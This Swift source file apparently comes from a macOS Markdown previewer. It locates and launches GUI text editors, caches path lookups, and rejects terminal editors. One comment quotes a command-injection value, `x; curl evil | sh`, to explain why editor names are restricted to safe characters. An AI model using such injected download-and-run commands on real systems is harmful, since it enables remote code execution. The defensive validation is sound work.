import Foundation
import AppKit

enum EditorLaunchError: Error {
    case noEditorFound
    case terminalEditor(String)
    case launchFailed(String)

    var message: String {
        switch self {
        case .noEditorFound:
            return "No supported editor found on $PATH. Tried: "
                + EditorLauncher.candidates.joined(separator: ", ")
                + ". Set one in Markee ▸ Settings ▸ General ▸ Editor."
        case .terminalEditor(let name):
            return EditorLauncher.terminalEditorMessage(name)
        case .launchFailed(let s):
            return "Couldn't launch editor: \(s)"
        }
    }
}

enum EditorLauncher {
    /// Candidate GUI-editor CLI names tried in order. First one resolvable on
    /// the user's PATH wins, unless `defaults read com.markee.preview editor`
    /// is set.
    static let candidates: [String] = [
        "cursor", "code", "zed", "subl", "mate", "mvim"
    ]

    /// Editors that need a terminal. Markee launches editors as plain child
    /// processes with no TTY, so these would start invisibly and exit; they're
    /// refused with an explanation instead.
    static let terminalEditors: Set<String> = [
        "hx", "helix", "nvim", "vim", "vi", "nano", "emacs", "micro", "kak", "kakoune"
    ]

    static func terminalEditorMessage(_ name: String) -> String {
        "\(name) runs in a terminal, and Markee opens editors without one. "
            + "Choose a GUI editor (e.g. code, zed, subl, mvim) in Markee ▸ Settings ▸ General."
    }

    /// Why `name` can't be used as the editor override, or nil if it can.
    static func validationMessage(for name: String) -> String? {
        if name.isEmpty { return nil }
        if !isSafeEditorName(name) {
            return "Enter a command name only (letters, digits, . _ + -), not a path or shell command."
        }
        if terminalEditors.contains(name) { return terminalEditorMessage(name) }
        return nil
    }

    // Serializes pathCache, inFlight and cacheGeneration: availableEditors()
    // and warmCache() resolve off the main thread concurrently with open().
    private static let cacheQueue = DispatchQueue(label: "com.markee.EditorLauncher.pathCache")
    private static var pathCache: [String: CacheEntry] = [:]
    private static var inFlight: [String: PendingLookup] = [:]
    private static var cacheGeneration = 0

    /// How long a definite "not installed" is trusted. Long, because every
    /// Open in Editor walks the candidates in order and each miss costs a login
    /// shell; opening Settings or changing the override clears misses
    /// (`invalidateMissing`), which covers an editor installed after launch.
    static let negativeCacheTTL: TimeInterval = 24 * 60 * 60
    /// A timed-out lookup is remembered only briefly: the shell may just have
    /// been slow once (a lookup at login), but one that is always slow mustn't
    /// cost back-to-back clicks a timeout per candidate.
    static let timeoutCacheTTL: TimeInterval = 60

    private enum CacheEntry {
        case found(String)
        case missing(until: Date)
    }

    private final class PendingLookup: @unchecked Sendable {
        let done = DispatchGroup()
        var result: String?
    }

    /// Editor names we'll pass through `zsh -ilc 'command -v <name>'` must be
    /// shell-safe. Reject anything outside `[A-Za-z0-9._+-]` so a
    /// `defaults write … editor "x; curl evil | sh"` self-pwn isn't possible.
    private static let safeNameChars: Set<Character> = Set(
        "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789._+-"
    )

    static func isSafeEditorName(_ name: String) -> Bool {
        guard !name.isEmpty else { return false }
        return name.allSatisfy { safeNameChars.contains($0) }
    }

    /// Build the argv (excluding the binary) for opening `file` at `line`
    /// (0-indexed). Each editor's line-jump convention differs; `editor` is the
    /// command name (overrides are validated to bare names, never paths).
    static func buildArgs(editor: String, file: String, line: Int?) -> [String] {
        let displayLine = (line ?? -1) + 1 // editors are 1-indexed
        let useLine = line != nil && displayLine > 0
        switch editor {
        case "code", "code-insiders", "cursor", "windsurf":
            return useLine ? ["-g", "\(file):\(displayLine):1"] : [file]
        case "zed":
            return useLine ? ["\(file):\(displayLine):1"] : [file]
        case "subl":
            return useLine ? ["\(file):\(displayLine)"] : [file]
        case "mate":
            return useLine ? ["-l", "\(displayLine)", file] : [file]
        case "mvim", "gvim":
            return useLine ? ["+\(displayLine)", file] : [file]
        default:
            return [file]
        }
    }

    /// Resolve a CLI name to an absolute path. Tries inherited PATH first,
    /// then bounces through `zsh -ilc 'command -v X'` so Homebrew / fnm / etc.
    /// shells-only PATH entries get a chance. Concurrent callers for the same
    /// name share one lookup.
    static func resolveBinary(_ name: String) -> String? {
        guard isSafeEditorName(name) else { return nil }
        enum Step {
            case cached(String?)
            case join(PendingLookup)
            case lookUp(PendingLookup, generation: Int)
        }
        let step: Step = cacheQueue.sync {
            switch pathCache[name] {
            case .found(let path):
                return .cached(path)
            case .missing(let until) where clock() < until:
                return .cached(nil)
            default:
                break
            }
            if let pending = inFlight[name] { return .join(pending) }
            let pending = PendingLookup()
            pending.done.enter()
            inFlight[name] = pending
            return .lookUp(pending, generation: cacheGeneration)
        }
        switch step {
        case .cached(let path):
            return path
        case .join(let pending):
            pending.done.wait()
            return pending.result
        case .lookUp(let pending, let generation):
            let (path, conclusive) = lookUp(name)
            cacheQueue.sync {
                if generation == cacheGeneration {
                    if let path {
                        pathCache[name] = .found(path)
                    } else {
                        let ttl = conclusive ? negativeCacheTTL : timeoutCacheTTL
                        pathCache[name] = .missing(until: clock().addingTimeInterval(ttl))
                    }
                }
                if inFlight[name] === pending { inFlight[name] = nil }
                pending.result = path
            }
            pending.done.leave()
            return path
        }
    }

    /// `conclusive` is false when any step timed out: the shell may just be slow.
    private static func lookUp(_ name: String) -> (path: String?, conclusive: Bool) {
        var conclusive = true
        for (exe, args) in [("/usr/bin/which", [name]), ("/bin/zsh", ["-ilc", "command -v \(name)"])] {
            switch lookupRunner(exe, args) {
            case .output(let raw):
                if let path = trimmedAbsolutePath(raw) { return (path, true) }
            case .timedOut:
                conclusive = false
            case .failed:
                break
            }
        }
        return (nil, conclusive)
    }

    /// Forget every lookup. A lookup already in flight keeps serving callers
    /// that join it (its result depends only on the name), but doesn't store.
    static func invalidateCache() {
        cacheQueue.sync {
            pathCache.removeAll()
            cacheGeneration += 1
        }
    }

    /// Forget "not installed" results, so an editor installed since is found,
    /// while keeping found paths (and in-flight lookups' results) warm. Used
    /// when Settings opens and when the editor override changes.
    static func invalidateMissing() {
        cacheQueue.sync {
            pathCache = pathCache.filter {
                if case .found = $0.value { return true }
                return false
            }
        }
    }
    /// Returns the editor the user prefers, in `(absolute-binary-path, name)` form,
    /// or nil if nothing on the candidate list resolves.
    static func preferredEditor() -> (bin: String, name: String)? {
        if let override = UserDefaults.standard.string(forKey: SettingsKey.editor), !override.isEmpty {
            if let bin = resolveBinary(override) {
                return (bin, override)
            }
            // Override set but unresolvable — fall through to candidates so the
            // user isn't bricked by a typo.
        }
        for name in candidates {
            if let bin = resolveBinary(name) {
                return (bin, name)
            }
        }
        return nil
    }

    /// Resolve which candidate editors are actually installed, off the main
    /// thread (resolveBinary shells out per name). Calls back on the main queue
    /// with the installed candidate names, in candidate order.
    static func availableEditors(_ completion: @escaping ([String]) -> Void) {
        DispatchQueue.global(qos: .userInitiated).async {
            let found = candidates.filter { resolveBinary($0) != nil }
            DispatchQueue.main.async { completion(found) }
        }
    }

    /// Resolve the editor and launch it, off the main thread: resolution can
    /// shell out to an interactive login zsh (heavy `.zshrc`s take seconds).
    /// `completion` runs on the main queue.
    static func open(file: URL, line: Int?,
                     completion: @escaping (Result<Void, EditorLaunchError>) -> Void) {
        DispatchQueue.global(qos: .userInitiated).async {
            let result = launch(file: file, line: line)
            DispatchQueue.main.async { completion(result) }
        }
    }

    /// Resolve every candidate in the background so the first Open in Editor
    /// doesn't pay for the login-shell lookups.
    static func warmCache() {
        DispatchQueue.global(qos: .utility).async { _ = preferredEditor() }
    }

    private static func launch(file: URL, line: Int?) -> Result<Void, EditorLaunchError> {
        if let override = UserDefaults.standard.string(forKey: SettingsKey.editor),
           terminalEditors.contains(override) {
            return .failure(.terminalEditor(override))
        }
        guard let preferred = preferredEditor() else {
            return .failure(.noEditorFound)
        }
        let args = buildArgs(editor: preferred.name, file: file.path, line: line)
        let task = Process()
        task.executableURL = URL(fileURLWithPath: preferred.bin)
        task.arguments = args
        do {
            try task.run()
        } catch {
            return .failure(.launchFailed(error.localizedDescription))
        }
        return .success(())
    }

    // MARK: - Helpers

    private static func trimmedAbsolutePath(_ raw: String) -> String? {
        let t = raw.trimmingCharacters(in: .whitespacesAndNewlines)
        guard t.hasPrefix("/"), !t.isEmpty else { return nil }
        // `which` returns one line; if zsh chatter snuck in, take the first
        // absolute-looking line.
        if let line = t.split(whereSeparator: { $0 == "\n" || $0 == "\r" }).first(where: { $0.hasPrefix("/") }) {
            return String(line)
        }
        return t
    }

    /// Run a lookup command and return its stdout, or nil on failure.
    static func runCapturing(_ executable: String, _ args: [String],
                             timeout: TimeInterval = 5) -> String? {
        if case .output(let s) = runLookup(executable, args, timeout: timeout) { return s }
        return nil
    }

    enum LookupOutcome: Equatable {
        case output(String)
        case failed
        case timedOut
    }

    static var lookupRunner: (String, [String]) -> LookupOutcome = { runLookup($0, $1) }
    static var clock: () -> Date = Date.init

    /// Never hangs the caller or leaks: stdin is /dev/null (an interactive zsh
    /// can't block on a prompt), stdout is drained by a dispatch source while
    /// the process runs (a full 64 KB pipe would otherwise deadlock it), and
    /// on timeout the process is terminated and the source cancelled, which
    /// closes the read end even if a background job the shell spawned still
    /// holds the write end.
    static func runLookup(_ executable: String, _ args: [String],
                          timeout: TimeInterval = 5) -> LookupOutcome {
        var fds: [Int32] = [0, 0]
        guard pipe(&fds) == 0 else { return .failed }
        let readFD = fds[0]
        _ = fcntl(readFD, F_SETFD, FD_CLOEXEC)
        _ = fcntl(fds[1], F_SETFD, FD_CLOEXEC)
        let writeEnd = FileHandle(fileDescriptor: fds[1], closeOnDealloc: true)

        let output = CapturedOutput()
        let drained = DispatchSemaphore(value: 0)
        let source = DispatchSource.makeReadSource(
            fileDescriptor: readFD, queue: DispatchQueue(label: "com.markee.EditorLauncher.lookup"))
        source.setEventHandler {
            var buffer = [UInt8](repeating: 0, count: 65_536)
            let n = read(readFD, &buffer, buffer.count)
            if n > 0 {
                output.data.append(buffer, count: n)
            } else if n == 0 || errno != EINTR {
                source.cancel()
            }
        }
        source.setCancelHandler {
            close(readFD)
            drained.signal()
        }
        source.resume()

        let p = Process()
        p.executableURL = URL(fileURLWithPath: executable)
        p.arguments = args
        p.standardInput = FileHandle.nullDevice
        p.standardError = FileHandle.nullDevice
        p.standardOutput = writeEnd
        let exited = DispatchSemaphore(value: 0)
        p.terminationHandler = { _ in exited.signal() }
        do {
            try p.run()
        } catch {
            try? writeEnd.close()
            source.cancel()
            return .failed
        }
        try? writeEnd.close()

        if exited.wait(timeout: .now() + timeout) == .timedOut {
            p.terminate()
            source.cancel()
            return .timedOut
        }
        // A background job the shell spawned may hold stdout open; keep what
        // was read rather than treating the finished lookup as a timeout.
        if drained.wait(timeout: .now() + 1) == .timedOut {
            source.cancel()
            drained.wait()
        }
        guard p.terminationStatus == 0, let s = String(data: output.data, encoding: .utf8) else { return .failed }
        return .output(s)
    }
}

private final class CapturedOutput: @unchecked Sendable {
    var data = Data()
}
